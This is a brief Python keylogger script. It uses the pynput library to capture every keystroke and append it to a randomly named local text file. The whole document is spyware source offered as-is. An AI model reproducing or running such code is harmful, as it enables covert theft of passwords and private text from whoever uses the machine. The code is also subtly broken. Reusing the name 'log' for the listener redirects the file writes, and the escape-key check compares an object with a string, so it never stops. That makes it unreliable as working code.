import random
import sys
from pynput.keyboard import Listener

log_number = random.randint(0, 1000)
log = f'_{log_number}.txt'

def write_key(key):
    with open(f'{log}', 'a') as file:
        file.write(str(key))
    if key == 'Key.esc':
        sys.exit()

with Listener (on_press=write_key) as log:
    log.join()
